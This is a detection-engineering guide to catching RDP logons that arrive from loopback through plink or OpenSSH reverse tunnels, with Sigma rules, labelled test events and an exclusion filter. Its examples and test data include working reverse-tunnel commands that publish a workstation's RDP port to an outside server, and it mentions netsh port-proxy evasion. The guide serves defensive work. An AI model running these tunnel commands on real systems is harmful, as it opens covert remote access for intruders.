---
icon: hunt
title: RDP tunnelling
description: Catch RDP sessions that arrive from loopback through an SSH or plink tunnel, and the tunnel commands that build them.
badges: ["4624", "plink", "ssh", "filters"]
attack: ["T1572", "T1021.001"]
---

> [!TIP] Do this
> 1. Alert on event 4624 with `LogonType` `10` from `127.0.0.0/8` or `::1`. It fires whatever tool built the tunnel.
> 2. Add a process rule for `plink` and `ssh` with a remote forward to port 3389, matching plink by `OriginalFileName`.
> 3. Exclude servers where admins tunnel RDP through a local OpenSSH server in a [filter file](/docs/pipelines/filters), by host and account.

## The attack

A compromised workstation behind NAT cannot accept an inbound RDP connection from the internet, so the operator makes the workstation dial out instead. `plink.exe -ssh -P 443 -R 13389:127.0.0.1:3389 tunnel@203.0.113.10` opens an SSH session to their server and publishes the workstation's RDP port there. They then connect their RDP client to `127.0.0.1:13389` on their own server, and the session arrives on the workstation from the far end of the tunnel, which is the workstation itself. Windows OpenSSH does the same with `ssh.exe -R`, and since Windows 10 1809 that binary is signed by Microsoft and already installed.

Event 4624 on the workstation records that logon with `LogonType` `10` (RemoteInteractive) and `IpAddress` `127.0.0.1`, or `::1` when the tunnel resolved `localhost` to IPv6. An RDP session from another host never carries a loopback address, so this one event catches plink, OpenSSH, chisel and any other tunnel that ends on the same host.

## The broken rule

This rule keys on the address most write-ups show.

```sigma live targets="splunk,esql@ecs_windows,kusto@azure_monitor" focus="6-9"
title: RDP logon from loopback
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    IpAddress: '127.0.0.1'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker connects over a plink reverse tunnel", "EventID": 4624, "LogonType": "10", "IpAddress": "127.0.0.1", "TargetUserName": "jsmith", "Computer": "WS05.contoso.com"},
  {"_expect": true, "_note": "An attacker connects over an OpenSSH tunnel that resolved localhost to IPv6", "EventID": 4624, "LogonType": "10", "IpAddress": "::1", "TargetUserName": "jsmith", "Computer": "WS05.contoso.com"},
  {"_expect": false, "_note": "A user logs on at the console, which Windows also records from 127.0.0.1", "EventID": 4624, "LogonType": "2", "IpAddress": "127.0.0.1", "TargetUserName": "amoss", "Computer": "WS05.contoso.com"},
  {"_expect": false, "_note": "An admin connects with RDP from a jump host", "EventID": 4624, "LogonType": "10", "IpAddress": "192.0.2.25", "TargetUserName": "adm_jdoe", "Computer": "SRV12.contoso.com"}
]
```

Two events are wrong. Before reading on, try to stop console logons from alerting and catch the IPv6 tunnel.

## The fixed rule

Interactive console logons also report `127.0.0.1`, so the rule needs `LogonType` `10` to mean RDP. The `cidr` modifier covers the whole `127.0.0.0/8` range, because a tunnel can target `127.0.0.2` as easily as `127.0.0.1`, and a second value covers `::1`. The `kusto@azure_monitor` tab shows the range becoming `ipv4_is_in_range`, which is worth checking in your own backend because some convert it to a `127.*` wildcard instead.

Contoso's platform team reaches the payroll servers through an SSH bastion and forwards RDP to the OpenSSH server running on each one, so those sessions also arrive from loopback. The filter file allows that pattern on those hosts for the admin accounts only.

```sigma live targets="splunk,esql@ecs_windows,kusto@azure_monitor" focus="7-14"
title: RDP logon from loopback
id: 8a3f6d29-1c4e-4b7a-9e50-3d2b7f1c6a48
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    LogonType: '10'
  selection_loopback:
    - IpAddress|cidr: '127.0.0.0/8'
    - IpAddress: '::1'
  condition: all of selection*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker connects over a plink reverse tunnel", "EventID": 4624, "LogonType": "10", "IpAddress": "127.0.0.1", "TargetUserName": "jsmith", "Computer": "WS05.contoso.com"},
  {"_expect": true, "_note": "An attacker connects over an OpenSSH tunnel that resolved localhost to IPv6", "EventID": 4624, "LogonType": "10", "IpAddress": "::1", "TargetUserName": "jsmith", "Computer": "WS05.contoso.com"},
  {"_expect": false, "_note": "A user logs on at the console, which Windows also records from 127.0.0.1", "EventID": 4624, "LogonType": "2", "IpAddress": "127.0.0.1", "TargetUserName": "amoss", "Computer": "WS05.contoso.com"},
  {"_expect": false, "_note": "An admin connects with RDP from a jump host", "EventID": 4624, "LogonType": "10", "IpAddress": "192.0.2.25", "TargetUserName": "adm_jdoe", "Computer": "SRV12.contoso.com"},
  {"_expect": false, "_note": "An admin reaches a payroll server through the SSH bastion", "EventID": 4624, "LogonType": "10", "IpAddress": "127.0.0.1", "TargetUserName": "adm_jdoe", "Computer": "PAY01.contoso.com"},
  {"_expect": true, "_note": "An attacker tunnels into the same payroll server as a normal user", "EventID": 4624, "LogonType": "10", "IpAddress": "127.0.0.1", "TargetUserName": "jsmith", "Computer": "PAY01.contoso.com"}
]
```
```yaml filter focus="8-10"
title: Contoso payroll servers take RDP through the SSH bastion
logsource:
  product: windows
  service: security
filter:
  rules:
    - 8a3f6d29-1c4e-4b7a-9e50-3d2b7f1c6a48 # RDP logon from loopback
  selection:
    Computer|startswith: 'PAY'
    TargetUserName|startswith: 'adm_'
  condition: not selection
```

All six events pass. SigmaHQ's [RDP over Reverse SSH Tunnel WFP](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_rdp_reverse_tunnel.yml) reaches the same conclusion from the firewall side, with event 5156 for connections between loopback and port 3389. I prefer the logon event, because it carries the account and most domains audit logons already, while 5156 is one of the noisiest events Windows can write.

## The tunnel command

The process rule catches the tunnel being built, which happens before anyone logs on and sometimes on a host where the logon never comes. It follows SigmaHQ's [Potential RDP Tunneling Via Plink](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_plink_susp_tunneling.yml) and [Potential RDP Tunneling Via SSH](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_ssh_rdp_tunneling.yml). Operators rename `plink.exe`, so the rule also matches the `OriginalFileName` `Plink` that SigmaHQ's renamed-plink rule uses.

```sigma live targets="splunk,esql@ecs_windows,kusto@microsoft_xdr" focus="6-14"
title: RDP forwarded through plink or ssh
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith:
        - '\plink.exe'
        - '\ssh.exe'
    - OriginalFileName: 'Plink'
  selection_cli:
    CommandLine|contains: ':3389'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker publishes the workstation's RDP port with plink over port 443", "Image": "C:\\Users\\Public\\plink.exe", "OriginalFileName": "Plink", "CommandLine": "plink.exe -ssh -P 443 -R 13389:127.0.0.1:3389 tunnel@203.0.113.10"},
  {"_expect": true, "_note": "An attacker renames plink to look like an updater", "Image": "C:\\ProgramData\\Updater\\upd.exe", "OriginalFileName": "Plink", "CommandLine": "upd.exe -ssh -P 22 -R 13389:127.0.0.1:3389 tunnel@203.0.113.10"},
  {"_expect": true, "_note": "An attacker uses the built-in OpenSSH client", "Image": "C:\\Windows\\System32\\OpenSSH\\ssh.exe", "OriginalFileName": "ssh.exe", "CommandLine": "ssh.exe -N -R 13389:localhost:3389 tunnel@203.0.113.10"},
  {"_expect": false, "_note": "A developer forwards a database port through the bastion", "Image": "C:\\Windows\\System32\\OpenSSH\\ssh.exe", "OriginalFileName": "ssh.exe", "CommandLine": "ssh.exe -L 5432:db01.contoso.com:5432 jdoe@bastion.contoso.com"}
]
```

An operator can forward a different local port to 3389 with `netsh interface portproxy` first, so the tunnel command never names 3389. SigmaHQ's [RDP Port Forwarding Rule Added Via Netsh.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_netsh_port_forwarding_3389.yml) covers that step, and the loopback logon rule above catches the session either way.

## Severity and blind spots

I run both rules at `high`. The logon rule misses a tunnel that ends on a different host, where the operator forwards through the workstation to `SRV12:3389` and the logon on SRV12 comes from the workstation's address. That pivot looks like an ordinary RDP session, and the best signal left is a workstation making RDP connections at all, which most networks can block at the host firewall long before a rule has to find it.

## References

- [SigmaHQ: RDP over Reverse SSH Tunnel WFP](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_rdp_reverse_tunnel.yml)
- [SigmaHQ: Potential RDP Tunneling Via Plink](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_plink_susp_tunneling.yml)
- [SigmaHQ: Potential RDP Tunneling Via SSH](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_ssh_rdp_tunneling.yml)
- [SigmaHQ: RDP Port Forwarding Rule Added Via Netsh.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_netsh_port_forwarding_3389.yml)
- [ATT&CK T1572: Protocol Tunneling](https://attack.mitre.org/techniques/T1572/)
